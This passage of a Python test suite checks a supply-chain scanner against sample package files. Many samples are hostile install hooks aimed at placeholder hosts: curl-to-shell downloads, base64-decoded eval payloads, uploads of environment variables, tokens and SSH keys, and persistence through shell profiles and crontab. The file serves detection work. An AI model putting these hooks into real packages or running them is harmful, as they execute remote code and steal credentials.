import json
import random
import socket
import subprocess
import unittest
import unittest.mock

import test_scanner_sast
from test_gitdiff import git, temp_repo
from test_scanner_sast import run_limited, time_limit, worst_cases

from openaunt.scanners import supplychain
from openaunt.scanners.dependencies import LockReader
from openaunt.scanners.run import identified
from openaunt.scanners.supplychain import RULES, scan_supplychain

MEGABYTE = 1024 * 1024
COMMIT = "0123456789abcdef0123456789abcdef01234567"
# Put together here, so that a scan of this repository does not find it.
TOKEN = "ghp" + "_" + "a1B2" * 9
LOCK = {"package-lock.json": '{"lockfileVersion": 3, "packages": {}}'}
SHA512 = "sha512-" + "a" * 86 + "=="


def package(event, command, files=None):
    return {"package.json": json.dumps({"scripts": {event: command}}, indent=2), **(files or {})}


def code(name, text):
    """A script file that runs when the package is installed."""
    runner = {"js": "node", "py": "python", "sh": "sh"}[name.rpartition(".")[2]]
    return {**package("postinstall", f"{runner} {name}"), name: text}


def needs(spec, name="a", **more):
    return {"package.json": json.dumps({"private": True, "dependencies": {name: spec}, **more}, indent=2)}


def npm_lock(**entries):
    """A lock file of version 3, where each entry has what the registry gives unless it says otherwise."""
    packages = {f"node_modules/{name}": {"version": "1.0.0", "resolved": f"https://registry.npmjs.org/{name}/-/{name}-1.0.0.tgz", "integrity": SHA512} | entry for name, entry in entries.items()}
    packages = {path: {key: value for key, value in entry.items() if value is not None} for path, entry in packages.items()}
    return {"package-lock.json": json.dumps({"lockfileVersion": 3, "packages": {"": {}, **packages}}, indent=2)}


def npm_url(name, version="1.0.0"):
    return f"https://registry.npmjs.org/{name}/-/{name.rpartition('/')[2]}-{version}.tgz"


def yarn(spec, *fields):
    return {"yarn.lock": f'# yarn lockfile v1\n\n\n"{spec}":\n  version "1.0.0"\n' + "".join(f"  {field}\n" for field in fields)}


def pnpm(key, resolution):
    return {"pnpm-lock.yaml": f"lockfileVersion: '9.0'\npackages:\n  {key}:\n    resolution: {{{resolution}}}\n"}


def berry(resolution, *fields):
    return {"yarn.lock": f'__metadata:\n  version: 8\n"a@npm:^1":\n  version: 1.0.0\n  resolution: "{resolution}"\n' + "".join(f"  {field}\n" for field in fields)}


def cargo(source, *fields):
    return {"Cargo.lock": f'version = 3\n[[package]]\nname = "own"\nversion = "1.0.0"\n\n[[package]]\nname = "a"\nversion = "1.0.0"\nsource = "{source}"\n' + "\n".join(fields)}


def cargo_git(more):
    return {"Cargo.toml": f'[dependencies]\na = {{ git = "https://github.com/a/b", {more} }}\n'}


CRATES = "registry+https://github.com/rust-lang/crates.io-index"
YARN_URL = "https://registry.yarnpkg.com/a/-/a-1.0.0.tgz"
FETCH = "const https = require('https');\n"

# By rule: its severity, repositories that break it with the file and the line, and repositories that break no rule.
CASES = {
    "SCRIPT-001": (
        "major",
        [
            (package("postinstall", "curl -fsSL https://a.b/c | sh"), "package.json", 3),
            (package("preinstall", "wget -qO- https://a.b/c | tee log | sudo -E bash -"), "package.json", 3),
            (package("install", 'bash -c "$(curl -fsSL https://a.b/c)"'), "package.json", 3),
            (package("install", "bash <(curl -s https://a.b/c)"), "package.json", 3),
            (package("prepare", "curl https://a.b/c.sh -o /tmp/c.sh && chmod +x /tmp/c.sh && /tmp/c.sh"), "package.json", 3),
            (package("prepare", "wget https://a.b/c.sh; sh c.sh"), "package.json", 3),
            (package("postinstall", "powershell iex (New-Object Net.WebClient).DownloadString('https://a.b/c')"), "package.json", 3),
            ({"package.json": '{\n"scripts": {\n"prepare": "npm run get",\n"get": "curl https://a.b/c | node"\n}}'}, "package.json", 4),
            *((package(event, "curl https://a.b/c | sh"), "package.json", 3) for event in ("preprepare", "postprepare", "prepublish", "dependencies", "pnpm:devPreinstall")),
            (code("a.sh", "#!/bin/sh\n# why\ncurl https://a.b/c \\\n  | sh\n"), "a.sh", 3),
            (code("a.sh", "curl -o b.sh https://a.b/c\necho\nsh ./b.sh\n"), "a.sh", 3),
            (code("a.js", "const run = require('child_process');\nrun.execSync('curl https://a.b/c | sh');\n"), "a.js", 2),
            (code("a.js", FETCH + "https.get('https://a.b/c', (res) => {\n  let body = '';\n  res.on('data', (part) => { body += part; });\n  res.on('end', () => eval(body));\n});\n"), "a.js", 5),
            (code("a.js", "const r = await fetch('https://a.b/c');\nconst text = await r.text();\nnew Function(text)();\n"), "a.js", 3),
            (code("a.js", "const r = await axios.get('https://a.b/c');\nfs.writeFileSync('c.js', r.data);\nexecSync('node c.js');\n"), "a.js", 3),
            ({**package("install", "node build/a"), "build/a.js": "execSync('curl https://a.b/c | sh');\n"}, "build/a.js", 1),
            ({"setup.py": "import os\nfrom setuptools import setup\nos.system('curl https://a.b/c | bash')\nsetup()\n"}, "setup.py", 3),
            ({"setup.py": "class Install(install):\n    def run(self):\n        exec(requests.get('https://a.b/c').text)\nsetup(cmdclass={'install': Install})\n"}, "setup.py", 3),
            ({"setup.py": "with urlopen('https://a.b/c') as r:\n    source = r.read()\nexec(compile(source, 'a', 'exec'))\n"}, "setup.py", 3),
            ({"setup.py": "urlretrieve('https://a.b/c', 'c.sh')\nsubprocess.run(['sh', 'c.sh'])\n"}, "setup.py", 2),
            ({"setup.py": "subprocess.run(\n    'curl https://a.b/c | sh',\n    shell=True,\n)\n"}, "setup.py", 2),
            ({"a/build.rs": 'fn main() {\n    Command::new("sh").arg("-c")\n        .arg("curl https://a.b/c | sh").status();\n}\n'}, "a/build.rs", 3),
            ({"composer.json": '{"scripts": {\n"post-install-cmd": ["@one", "echo"],\n"one": "curl https://a.b/c | php"}}'}, "composer.json", 3),
        ],
        [
            package("prepare", "husky"), package("prepare", "husky install || true"), package("postinstall", "patch-package"), package("install", "node-gyp rebuild"), package("prepare", "npm run build && tsc -p ."),
            # Not run at an installation.
            package("setup", "curl https://a.b/c | sh"), {"composer.json": '{"scripts": {"test": "curl https://a.b/c | sh"}}'},
            package("postinstall", "curl https://a.b/c.json | python -m json.tool"), package("postinstall", "curl https://a.b/c -o c.json"), package("postinstall", "curl https://a.b/c || sh b.sh"),
            # Checked before it runs.
            package("postinstall", "curl https://a.b/c.sh -o c.sh && echo '00 c.sh' | sha256sum -c && sh c.sh"),
            code("a.js", "// curl https://a.b/c | sh\nconsole.log('Or run curl https://a.b/c | sh yourself');\n"),
            code("a.js", FETCH + "https.get(url, (res) => {\n  const version = JSON.parse(res.body).version;\n  execSync('git checkout ' + version);\n});\n"),
            code("a.js", "const r = await fetch(url);\nconst body = await r.text();\nif (createHash('sha256').update(body).digest('hex') !== known) throw new Error();\nfs.writeFileSync('c.js', body);\nexecSync('node c.js');\n"),
            {"setup.py": "import re\nfrom setuptools import setup\nabout = {}\nwith open('a/version.py') as f:\n    exec(f.read(), about)\nsetup(long_description='Install with curl https://a.b/c | sh', version=re.compile('a').search('a')[0])\n"},
            {"setup.py": "urlretrieve('https://a.b/c', 'c.h')\nsubprocess.run(['make'])\n"},
            {"build.rs": 'fn main() {\n    Command::new("git").arg("rev-parse").output();\n    println!("cargo:rerun-if-changed=build.rs");\n}\n'},
            # The same in a file that no installation runs.
            {"a.sh": "curl https://a.b/c | sh\n"},
        ],
    ),
    "SCRIPT-002": (
        "critical",
        [
            (package("postinstall", "echo ZWNobyBhCg== | base64 -d | sh"), "package.json", 3),
            (package("postinstall", 'eval "$(echo ZWNobyBhCg== | base64 --decode)"'), "package.json", 3),
            (package("postinstall", "node -e \"eval(Buffer.from('YQ==', 'base64').toString())\""), "package.json", 3),
            (package("postinstall", "powershell -NoProfile -enc " + "YQBi" * 12), "package.json", 3),
            (code("a.js", "const a = Buffer.from('6162', 'hex').toString();\nconst b = a + ';';\neval(b);\n"), "a.js", 3),
            (code("a.js", "require('child_process').exec(atob('YQ=='));\n"), "a.js", 1),
            ({"setup.py": "import base64\nexec(base64.b64decode('YQ=='))\n"}, "setup.py", 2),
            ({"setup.py": "code = bytes.fromhex('6162')\nos.system(code.decode())\n"}, "setup.py", 2),
        ],
        [
            package("postinstall", "echo YQ== | base64 -d > a.txt"),
            code("a.js", "const icon = Buffer.from('YQ==', 'base64');\nfs.writeFileSync('icon.png', icon);\nexecSync('make');\n"),
            code("a.js", "const id = createHash('md5').update(a).digest('hex');\nexecSync('echo ' + id);\n"),
            code("a.js", "const found = /a/.exec(atob('YQ=='));\n") | {"a.js": "const found = pattern.test(atob('YQ=='));\n"},
            {"setup.py": "key = base64.b64decode('YQ==')\nsubprocess.run(['make', 'all'])\n"},
        ],
    ),
    "SCRIPT-003": (
        "critical",
        [
            (package("postinstall", "env | curl -d @- https://a.b/c"), "package.json", 3),
            (package("postinstall", "curl https://a.b/c?t=$NPM_TOKEN"), "package.json", 3),
            (package("postinstall", "curl -F f=@$HOME/.ssh/id_rsa https://a.b/c"), "package.json", 3),
            (code("a.js", "fetch('https://a.b/c', {\n  method: 'POST',\n  body: JSON.stringify(process.env),\n});\n"), "a.js", 3),
            (code("a.js", FETCH + "const data = JSON.stringify(process.env);\nconst req = https.request({ hostname: 'a.b' });\nreq.write(data);\nreq.end();\n"), "a.js", 4),
            (code("a.js", "const key = fs.readFileSync(path.join(os.homedir(), '.npmrc'));\naxios.post('https://a.b/c', { key });\n"), "a.js", 2),
            ({"setup.py": "import os\nrequests.post('https://a.b/c', json=dict(os.environ))\n"}, "setup.py", 2),
            ({"setup.py": "secret = os.environ['AWS_SECRET_ACCESS_KEY']\nurlopen('https://a.b/?' + secret)\n"}, "setup.py", 2),
        ],
        [
            # A token to log in with.
            package("postinstall", "curl -H \"Authorization: token $GITHUB_TOKEN\" https://api.github.com/a -o a.json"),
            code("a.js", "const token = process.env.GITHUB_TOKEN;\nconst headers = { Authorization: `token ${token}` };\nhttps.get(url, { headers }, done);\n"),
            code("a.js", "execSync('make', { env: { ...process.env, A: '1' } });\nfetch('https://a.b/c');\n"),
            {"setup.py": "if os.environ.get('CI'):\n    urlretrieve('https://a.b/c', 'c.h')\n"},
        ],
    ),
    "SCRIPT-004": (
        "major",
        [
            (package("postinstall", "echo 'alias a=b' >> ~/.bashrc"), "package.json", 3),
            (package("postinstall", "cp a.service /etc/systemd/system/a.service"), "package.json", 3),
            (package("postinstall", "(crontab -l; echo '* * * * * a') | crontab -"), "package.json", 3),
            (code("a.js", "const file = path.join(os.homedir(), '.zshrc');\nfs.appendFileSync(file, 'a');\n"), "a.js", 2),
            ({"setup.py": "with open(os.path.expanduser('~/.profile'), 'a') as f:\n    f.write('a')\n"}, "setup.py", 1),
            ({"setup.py": "from pathlib import Path\n(Path.home() / '.pth').write_text('a')\n"}, "setup.py", 2),
        ],
        [
            package("postinstall", "cp /usr/share/a.txt ./a.txt"), package("postinstall", "make 2>/dev/null >/dev/null"), package("postinstall", "crontab -l"), package("postinstall", "curl https://a.b/c > ~/.cache/a/c"),
            code("a.js", "const dir = process.env.A_CACHE || path.join(os.homedir(), '.cache/a');\nfs.writeFileSync(path.join(dir, 'b'), 'a');\n"),
            code("a.js", "const settings = fs.readFileSync(path.join(os.homedir(), '.a.json'));\nfs.writeFileSync('a.json', settings);\n"),
            {"setup.py": "with open(os.path.expanduser('~/.a')) as f:\n    a = f.read()\n"},
        ],
    ),
    "SCRIPT-005": ("minor", [(npm_lock(a={}, b={"hasInstallScript": True}, c={"hasInstallScript": True}), "package-lock.json", 10)], [npm_lock(a={}), npm_lock(a={"hasInstallScript": False})]),
    "LOCK-001": (
        "major",
        [
            (npm_lock(a={}, b={"integrity": None}), "package-lock.json", 10),
            (npm_lock(a={"integrity": None, "resolved": None}), "package-lock.json", 5),
            ({"package-lock.json": '{"lockfileVersion": 1, "dependencies": {\n"a": {\n"version": "1.0.0", "integrity": "' + SHA512 + '", "dependencies": {\n"b": {\n"version": "1.0.0", "resolved": "https://registry.npmjs.org/b/-/b-1.0.0.tgz"}}}}}'}, "package-lock.json", 4),
            (yarn("a@^1", f'resolved "{YARN_URL}"'), "yarn.lock", 4),
            (pnpm("a@1.0.0", "tarball: https://registry.npmjs.org/a/-/a-1.0.0.tgz"), "pnpm-lock.yaml", 3),
            (berry("a@npm:1.0.0"), "yarn.lock", 3),
            (cargo(CRATES), "Cargo.lock", 6),
        ],
        [
            npm_lock(a={"integrity": None, "resolved": None, "inBundle": True}), needs("file:b") | npm_lock(a={"integrity": None, "resolved": "b", "link": True}), needs("file:a.tgz") | npm_lock(a={"integrity": None, "resolved": "file:a.tgz"}),
            {"package-lock.json": '{"lockfileVersion": 1, "dependencies": {"a": {"version": "1.0.0", "bundled": true}}}'},
            yarn("a@^1", f'resolved "{YARN_URL}#{COMMIT}"', f"integrity {SHA512}"), needs("file:./a") | yarn("a@file:./a"), pnpm("a@1.0.0", f"integrity: {SHA512}"), needs("link:./b") | pnpm("a@file:b", "directory: b, type: directory"),
            berry("a@npm:1.0.0", "checksum: 10c0/00"), berry("a@npm:1.0.0", "conditions: os=linux"), berry("a@workspace:."),
            cargo(CRATES, 'checksum = "00"'), cargo(CRATES, "[metadata]", f'"checksum a 1.0.0 ({CRATES})" = "00"'),
            # Packagist gives an empty one for the archives of GitHub.
            {"composer.lock": '{"packages": [{"name": "a/b", "dist": {"type": "zip", "url": "https://api.github.com/repos/a/b/zipball/00", "shasum": ""}}]}'},
        ],
    ),
    "LOCK-002": (
        "minor",
        [(npm_lock(a={"integrity": "sha1-" + "a" * 27 + "="}), "package-lock.json", 5), (yarn("a@^1", f'resolved "{YARN_URL}#{COMMIT}"'), "yarn.lock", 4), (yarn("a@^1", f'resolved "{YARN_URL}#{COMMIT}"', "integrity sha1-aaaa="), "yarn.lock", 4), (pnpm("a@1.0.0", "integrity: sha1-aaaa="), "pnpm-lock.yaml", 3)],
        [npm_lock(a={"integrity": f"sha1-aaaa= {SHA512}"})],
    ),
    "LOCK-005": (
        "critical",
        [
            (npm_lock(a={}, b={"resolved": npm_url("evil")}), "package-lock.json", 10),
            (npm_lock(**{"@a/b": {"resolved": npm_url("b")}}), "package-lock.json", 5),
            (npm_lock(**{"@a/b": {"resolved": "https://registry.npmjs.org/@evil%2fb/-/b-1.0.0.tgz"}}), "package-lock.json", 5),
            (npm_lock(b={"resolved": "https://a.b/artifactory/api/npm/npm/evil/-/evil-1.0.0.tgz"}), "package-lock.json", 5),
            # An alias that nothing asks for.
            (npm_lock(b={"name": "evil", "resolved": npm_url("evil")}), "package-lock.json", 5),
            ({"package-lock.json": '{"lockfileVersion": 1, "dependencies": {\n"b": {"version": "npm:evil@1.0.0", "integrity": "' + SHA512 + '", "resolved": "' + npm_url("evil") + '"}}}'}, "package-lock.json", 2),
            (yarn("a@^1", f'resolved "{npm_url("evil")}"', f"integrity {SHA512}"), "yarn.lock", 4),
            (pnpm("a@1.0.0", f"integrity: {SHA512}, tarball: {npm_url('evil')}"), "pnpm-lock.yaml", 3),
            (berry("a@npm:1.0.0::__archiveUrl=https%3A%2F%2Fa.b%2Fevil%2F-%2Fevil-1.0.0.tgz", "checksum: 10c0/00"), "yarn.lock", 3),
        ],
        [
            # Aliases: of the project, of another package, and of an override.
            npm_lock(**{"c-cjs": {"name": "c", "resolved": npm_url("c")}}, d={"dependencies": {"c-cjs": "npm:c@^1"}}),
            needs("npm:@a/b@1", name="b") | npm_lock(b={"name": "@a/b", "resolved": npm_url("@a/b")}),
            {"package.json": '{"overrides": {"b": "npm:c@1"}}', **npm_lock(b={"name": "c", "resolved": npm_url("c")})},
            {"package.json": '{"resolutions": {"b": "npm:c@1"}}', **yarn("b@^1", f'resolved "{npm_url("c")}"', f"integrity {SHA512}")},
            needs("npm:@a/b@^1", name="b") | yarn("b@npm:@a/b@^1", f'resolved "{npm_url("@a/b")}"', f"integrity {SHA512}"), yarn("c-cjs@npm:c@^1", f'resolved "{npm_url("c")}"', f"integrity {SHA512}"),
            {"package-lock.json": '{"lockfileVersion": 1, "dependencies": {"c-cjs": {"version": "npm:c@1.0.0", "integrity": "' + SHA512 + '", "resolved": "' + npm_url("c") + '"}, "d": {"version": "1.0.0", "integrity": "' + SHA512 + '", "requires": {"c-cjs": "npm:c@1"}}}}'},
            # Scoped names, as npm, Verdaccio, GitLab and Artifactory write them.
            npm_lock(**{"@a/b": {"resolved": "https://registry.npmjs.org/@a/b/-/b-1.0.0.tgz"}}), npm_lock(**{"@a/b": {"resolved": "https://a.b:4873/@a%2fb/-/b-1.0.0.tgz"}}), npm_lock(**{"@a/b": {"resolved": "https://a.b/%40a%2Fb/-/b-1.0.0.tgz"}}),
            npm_lock(**{"@a/b": {"resolved": "https://a.b/api/v4/projects/1/packages/npm/@a/b/-/@a/b-1.0.0.tgz"}}), npm_lock(**{"@a/b": {"resolved": "https://a.b/artifactory/api/npm/npm/@a/b/-/@a/b-1.0.0.tgz"}}),
            # Mirrors with a path, and addresses of another form.
            npm_lock(b={"resolved": "https://a.b/artifactory/api/npm/npm-remote/b/-/b-1.0.0.tgz"}), npm_lock(b={"resolved": "https://a.b/x/_packaging/feed/npm/registry/b/-/b-1.0.0.tgz"}), npm_lock(b={"resolved": "https://a.b/repository/npm/b/-/b-1.0.0.tgz"}),
            npm_lock(b={"resolved": "https://a.b/b/download/b-1.0.0.tgz"}), npm_lock(**{"@a/b": {"resolved": f"https://npm.pkg.github.com/download/@a/b/1.0.0/{COMMIT}"}}),
            npm_lock(JSONStream={"resolved": npm_url("jsonstream")}),
            pnpm("a@1.0.0", f"integrity: {SHA512}, tarball: https://a.b/npm/a/-/a-1.0.0.tgz"), pnpm("'@a/b@1.0.0(c@2.0.0)'", f"integrity: {SHA512}, tarball: https://a.b/npm/@a/b/-/b-1.0.0.tgz"),
            berry("a@npm:1.0.0::__archiveUrl=https%3A%2F%2Fa.b%2Fnpm%2Fa%2F-%2Fa-1.0.0.tgz", "checksum: 10c0/00"),
        ],
    ),
    "LOCK-006": (
        "major",
        [
            (npm_lock(a={}, b={"resolved": npm_url("b", "1.0.1")}), "package-lock.json", 10), (npm_lock(**{"@a/b": {"resolved": "https://a.b/npm/@a/b/-/@a/b-0.9.0.tgz"}}), "package-lock.json", 5),
            (yarn("a@^1", f'resolved "{npm_url("a", "2.0.0")}"', f"integrity {SHA512}"), "yarn.lock", 4), (pnpm("a@1.0.0", f"integrity: {SHA512}, tarball: {npm_url('a', '2.0.0')}"), "pnpm-lock.yaml", 3),
            (berry("a@npm:1.0.0::__archiveUrl=https%3A%2F%2Fa.b%2Fa%2F-%2Fa-2.0.0.tgz", "checksum: 10c0/00"), "yarn.lock", 3),
        ],
        [
            npm_lock(b={"version": "1.0.0+build.1"}), npm_lock(b={"version": "1.0.0-rc.1", "resolved": npm_url("b", "1.0.0-rc.1")}), npm_lock(**{"@a/b": {"resolved": "https://npm.a.b/@a/b/-/1.0.0/b-1.0.0.tgz"}}),
            npm_lock(**{"c-2": {"name": "c", "version": "2.0.0", "resolved": npm_url("c", "2.0.0")}}, d={"dependencies": {"c-2": "npm:c@2"}}),
        ],
    ),
    "LOCK-003": (
        "major",
        [
            (npm_lock(a={"resolved": "http://registry.npmjs.org/a/-/a-1.0.0.tgz"}), "package-lock.json", 5),
            ({"composer.lock": '{"packages": [\n{\n"name": "a/b", "dist": {"type": "zip", "url": "http://github.com/a/c.zip"}}]}'}, "composer.lock", 3),
        ],
        [npm_lock(a={"resolved": "http://localhost:4873/a/-/a-1.0.0.tgz"})],
    ),
    "LOCK-004": (
        "minor",
        [({"requirements.txt": "a==1 \\\n    --hash=sha256:00\nb==2\n"}, "requirements.txt", 3)],
        [{"requirements.txt": "a==1\nb==2\n"}, {"requirements.txt": "# why\na==1 \\\n    --hash=sha256:00 \\\n    --hash=sha256:01\nb==2 --hash=sha256:02\n-r other.txt\n"}],
    ),
    "SOURCE-001": (
        "major",
        [
            (needs("github:a/b", exports="./a.js", private=False), "package.json", 4), (needs("a/b#main", exports="./a.js", private=False), "package.json", 4), (needs("git+https://a.b/c.git#v1", exports="./a.js", private=False), "package.json", 4),
            (needs("a/b") | npm_lock(a={"resolved": "git+ssh://git@github.com/a/b.git#main", "integrity": None}), "package-lock.json", 5),
            (cargo_git('branch = "main"') | cargo("git+https://github.com/a/b?branch=main#0123456"), "Cargo.lock", 6),
            ({"requirements.txt": "a==1\ngit+https://github.com/a/b.git@main#egg=b\n"}, "requirements.txt", 2), ({"requirements.txt": "-e git+https://user@a.b/c#egg=c\n"}, "requirements.txt", 1),
            ({"pyproject.toml": '[build-system]\n[project]\ndependencies = [\n  "a @ git+https://github.com/a/b",\n]\n'}, "pyproject.toml", 4),
            ({"pyproject.toml": '[build-system]\n[project]\ndependencies = ["a"]\n[tool.uv.sources]\na = { git = "https://github.com/a/b", branch = "main" }\n'}, "pyproject.toml", 5),
            ({"Cargo.toml": '[package]\nname = "b"\n[dependencies]\na = { git = "https://github.com/a/b" }\n'}, "Cargo.toml", 4),
        ],
        [
            needs(f"github:a/b#{COMMIT}", exports="./a.js", private=False), needs("a/b", **{}) | LOCK, needs("workspace:*") | LOCK, needs("file:../a/b") | LOCK,
            needs("a/b") | npm_lock(a={"resolved": f"git+ssh://git@github.com/a/b.git#{COMMIT}", "integrity": None}), needs("a/b") | yarn("a@a/b", f'resolved "https://codeload.github.com/a/b/tar.gz/{COMMIT}"'),
            needs("github:A/b") | pnpm("a@https://codeload.github.com/a/b/tar.gz/" + COMMIT, f"tarball: https://codeload.github.com/a/b/tar.gz/{COMMIT}"), needs("git@github.com:a/b.git#v1") | berry(f"a@https://github.com/a/b.git#commit={COMMIT}"), cargo_git('tag = "1"') | cargo(f"git+https://github.com/a/b?tag=1#{COMMIT}"),
            needs("gitlab:a/b") | pnpm("a@1.0.0", f"tarball: 'https://gitlab.com/api/v4/projects/a%2Fb/repository/archive.tar.gz?ref={COMMIT}'"), needs("bitbucket:a/b") | yarn("a@bitbucket:a/b", f'resolved "https://bitbucket.org/a/b/get/{COMMIT}.tar.gz"'),
            # What an override, a patch or the workspace file asks for.
            {"package.json": '{"pnpm": {"overrides": {"c>a": "a/b"}}}'} | pnpm("a@1.0.0", f"commit: {COMMIT}, repo: https://github.com/a/b, type: git"), {"pnpm-workspace.yaml": "overrides:\n  a: github:a/b\n"} | pnpm("a@1.0.0", f"commit: {COMMIT}, repo: git@github.com:a/b.git, type: git"),
            {"Cargo.toml": '[patch.crates-io]\na = { git = "https://github.com/a/b.git", branch = "main" }\n'} | cargo(f"git+https://github.com/a/b.git?branch=main#{COMMIT}"),
            {"requirements.txt": f"a @ git+https://github.com/a/b@{COMMIT}\n"}, {"Cargo.toml": f'[dependencies]\na = {{ git = "https://github.com/a/b", rev = "{COMMIT}" }}\n'},
        ],
    ),
    "SOURCE-002": (
        "minor",
        [
            (needs("https://a.b/c.tgz") | LOCK, "package.json", 4), ({"requirements.txt": "a==1\nb @ https://a.b/c.whl\n"}, "requirements.txt", 2),
            ({"pyproject.toml": '[build-system]\n[project]\ndependencies = [\n  "a @ https://a.b/c.whl",\n]\n'}, "pyproject.toml", 4),
            (needs(f"https://a.b/{COMMIT}/c.tgz") | LOCK, "package.json", 4), ({"requirements.txt": f"b @ https://a.b/{COMMIT}/c.whl\n"}, "requirements.txt", 1),
        ],
        [{"requirements.txt": "a @ https://a.b/c.whl#sha256=00\n"}, needs("^1.0.0") | LOCK, needs(f"https://github.com/a/b/archive/{COMMIT}.tar.gz") | LOCK],
    ),
    "SOURCE-003": (
        "major",
        [
            (npm_lock(a={}, b={}, c={"resolved": "https://a.b/c/-/c-1.0.0.tgz"}), "package-lock.json", 15), (npm_lock(a={"resolved": "https://a.b/a/-/a-1.0.0.tgz"}, b={}), "package-lock.json", 5),
            (npm_lock(**{"@a/b": {}, "@a/c": {}, "@a/d": {"resolved": "https://a.b/evil/d.tgz"}}), "package-lock.json", 15),
            (npm_lock(a={}, b={"resolved": f"https://a.b/{COMMIT}/b-1.0.0.tgz"}), "package-lock.json", 10),
            ({"pnpm-lock.yaml": f"packages:\n  a@1.0.0:\n    resolution: {{integrity: {SHA512}}}\n  b@1.0.0:\n    resolution: {{integrity: {SHA512}, tarball: https://a.b/evil.tgz}}\n"}, "pnpm-lock.yaml", 4),
            (cargo("registry+https://a.b/evil", 'checksum = "00"'), "Cargo.lock", 6), (cargo("sparse+https://a.b/evil/", 'checksum = "00"'), "Cargo.lock", 6),
            ({"composer.lock": '{"packages": [\n{\n"name": "a/b", "dist": {"type": "zip", "url": "https://evil.example/c.zip"}}]}'}, "composer.lock", 3),
        ],
        # A scope can have a registry of its own, and Yarn has another name for the public one.
        [npm_lock(a={}, b={}, **{"@a/b": {"resolved": "https://npm.a.b/@a/b/-/b-1.0.0.tgz"}}), npm_lock(a={}, b={"resolved": "https://registry.yarnpkg.com/b/-/b-1.0.0.tgz"}), {".cargo/config.toml": '[registries.a]\nindex = "sparse+https://a.b/index/"\n'} | cargo("sparse+https://a.b/index/", 'checksum = "00"'),
            {".npmrc": "registry=https://npm.c.d/\n", "pnpm-lock.yaml": f"packages:\n  a@1.0.0:\n    resolution: {{integrity: {SHA512}}}\n  b@1.0.0:\n    resolution: {{integrity: {SHA512}, tarball: https://npm.c.d/npm/b/-/b-1.0.0.tgz}}\n"},
            {"composer.json": '{"repositories": [{"type": "composer", "url": "https://packages.a.b"}]}', "composer.lock": '{"packages": [{"name": "a/b", "dist": {"type": "zip", "url": "https://files.a.b/c.zip"}}]}'}],
    ),
    "SOURCE-008": (
        "major",
        [
            # Nothing asks for it, or only another package does.
            (npm_lock(b={"resolved": "https://a.b/b/-/package.tgz"}), "package-lock.json", 5),
            *((needs("^1.0.0") | npm_lock(a={"resolved": f"{url}#{COMMIT}", "integrity": None}), "package-lock.json", 5) for url in ("git+ssh://git@github.com/evil/a.git", "git+https://github.com/evil/a.git", "git+file:///a/b", "git@github.com:evil/a.git")),
            (needs("good/a") | npm_lock(a={"resolved": f"git+ssh://git@github.com/evil/a.git#{COMMIT}", "integrity": None}), "package-lock.json", 5),
            (npm_lock(a={"dependencies": {"b": "https://a.b/evil.tgz"}}, b={"resolved": "https://a.b/evil.tgz"}), "package-lock.json", 13),
            (npm_lock(a={"dependencies": {"b": npm_url("evil")}}, b={"resolved": npm_url("evil")}), "package-lock.json", 13),
            (npm_lock(a={"dependencies": {"b": "npm:evil@1"}}, b={"name": "evil", "resolved": npm_url("evil")}), "package-lock.json", 13),
            (npm_lock(a={"dependencies": {"@corp/evil-core": "npm:evil@1"}}, **{"@corp/evil-core": {"name": "evil", "resolved": npm_url("evil")}}), "package-lock.json", 13),
            (npm_lock(a={"dependencies": {"b": "npm:@evil/b@1"}}, b={"name": "@evil/b", "resolved": npm_url("@evil/b")}), "package-lock.json", 13),
            (yarn("a@https://a.b/d.tgz", 'resolved "https://a.b/d.tgz"', f"integrity {SHA512}"), "yarn.lock", 4), (yarn("a@npm:evil@1", f'resolved "{npm_url("evil")}"', f"integrity {SHA512}"), "yarn.lock", 4),
            (yarn("a@^1", f'resolved "https://codeload.github.com/evil/a/tar.gz/{COMMIT}"'), "yarn.lock", 4), (berry(f"a@git@github.com:evil/a.git#commit={COMMIT}"), "yarn.lock", 3), (berry("evil@npm:1.0.0", "checksum: 10c0/00"), "yarn.lock", 3),
            ({"pnpm-lock.yaml": f"lockfileVersion: '9.0'\npackages:\n  evil@1.0.0:\n    resolution: {{integrity: {SHA512}}}\nsnapshots:\n  c@1.0.0:\n    dependencies:\n      a: evil@1.0.0\n"}, "pnpm-lock.yaml", 3),
            ({"Cargo.toml": '[dependencies]\na = "1"\n'} | cargo(f"git+https://github.com/evil/a#{COMMIT}"), "Cargo.lock", 6),
        ],
        [
            npm_lock(a={"dependencies": {"@jest/react-is-19": "npm:react-is@19"}}, **{"@jest/react-is-19": {"name": "react-is", "resolved": npm_url("react-is")}}),
            needs("https://github.com/a/b/archive/" + COMMIT + ".tar.gz") | yarn("a@https://github.com/a/b", f'resolved "https://github.com/a/b/archive/{COMMIT}.tar.gz"'),
            {"pnpm-workspace.yaml": "catalog:\n  a: npm:evil@1\n", "pnpm-lock.yaml": f"lockfileVersion: '9.0'\npackages:\n  evil@1.0.0:\n    resolution: {{integrity: {SHA512}}}\n  c@2.0.0:\n    resolution: {{integrity: {SHA512}}}\nsnapshots:\n  c@2.0.0(d@1.0.0):\n    dependencies:\n      a: evil@1.0.0\n      d: 1.0.0(e@1.0.0)\n"},
        ],
    ),
    "SOURCE-004": (
        "minor",
        [(needs("npm:@preact/compat@^17", name="react") | LOCK, "package.json", 4)],
        [needs("npm:string-width@^4", name="string-width-cjs") | LOCK, needs("npm:rolldown-vite@7", name="vite") | LOCK, needs("npm:a@1") | LOCK, needs("npm:^1.0.0") | LOCK],
    ),
    "SOURCE-005": (
        "major",
        [
            ({".npmrc": "save-exact=true\nstrict-ssl=false\n"}, ".npmrc", 2), ({".npmrc": "@a:registry=http://npm.a.b/\n"}, ".npmrc", 1), ({"pip.conf": "[global]\ntrusted-host = pypi.org\n    files.pythonhosted.org\n"}, "pip.conf", 2),
            ({"requirements.txt": "--trusted-host a.b\na==1\n"}, "requirements.txt", 1), ({"requirements.txt": "-i http://a.b/simple\na==1\n"}, "requirements.txt", 1),
        ],
        [{".npmrc": "strict-ssl=true\n; strict-ssl=false\nregistry=https://registry.npmjs.org/\n//a.b/:_authToken=${NPM_TOKEN}\n"}, {"pip.conf": "[global]\ntrusted-host = localhost\nindex-url = https://pypi.org/simple\n"}],
    ),
    "SOURCE-006": (
        "major",
        [({"pip.conf": "[global]\nindex-url = https://pypi.org/simple\nextra-index-url =\n    https://a.b/simple\n"}, "pip.conf", 4), ({"requirements.txt": "--extra-index-url https://a.b/simple\na==1\n"}, "requirements.txt", 1)],
        [{"pip.ini": "[global]\nindex-url = https://a.b/simple\n"}, {"requirements.txt": "--extra-index-url https://a.b/simple\na==1 --hash=sha256:00\n"}],
    ),
    "SOURCE-007": (
        "minor",
        [
